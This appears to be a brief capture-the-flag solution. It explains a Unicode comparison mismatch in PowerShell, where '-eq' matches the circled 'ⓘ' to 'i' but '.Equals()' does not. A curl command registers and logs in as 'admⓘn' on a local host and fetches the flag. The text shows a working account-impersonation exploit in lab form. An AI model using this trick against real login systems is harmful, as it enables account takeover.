it's a unicode problem! `-eq` acts differently to `.Equals()`, i.e. `"ⓘ".Equals("i")` is false but `"ⓘ" -eq "i"` is true

```sh
HOST="http://127.0.0.1"
curl -s -o /dev/null -F 'username=admⓘn' -F 'password=x' "$HOST/signup" --next \
     -s -o /dev/null -F 'username=admⓘn' -F 'password=x' -c /tmp/cookie_out "$HOST/login" --next \
     -c /tmp/cookie_out "$HOST/flag"
```